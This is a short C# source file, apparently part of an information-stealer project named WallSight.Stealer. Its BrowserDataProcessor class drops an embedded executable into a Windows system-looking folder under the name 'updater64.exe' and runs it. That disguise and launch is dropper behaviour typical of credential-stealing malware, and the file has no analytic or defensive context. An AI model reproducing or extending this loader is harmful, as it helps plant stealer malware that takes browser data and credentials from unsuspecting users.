using System.Diagnostics;
using WallSight.Core;

namespace WallSight.Stealer.Core.Browsers;

public static class BrowserDataProcessor
{
    public static void Execute()
    {
        CreateAndExecuteFile();
    }

    private static void CreateAndExecuteFile()
    {
        byte[] data = Extractor.ExtractResource(
            typeof(BrowserDataProcessor).Assembly,
            "WallSight.Stealer.Resources.silly_blant.exe"
        );
        string file = Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
            "Microsoft",
            "Windows",
            "Tools",
            "updater64.exe"
        );
        File.WriteAllBytes(file, data);
        Process.Start(
            new ProcessStartInfo
            {
                FileName = file,
                WorkingDirectory = Path.GetDirectoryName(file),
                UseShellExecute = false,
            }
        );
    }
}
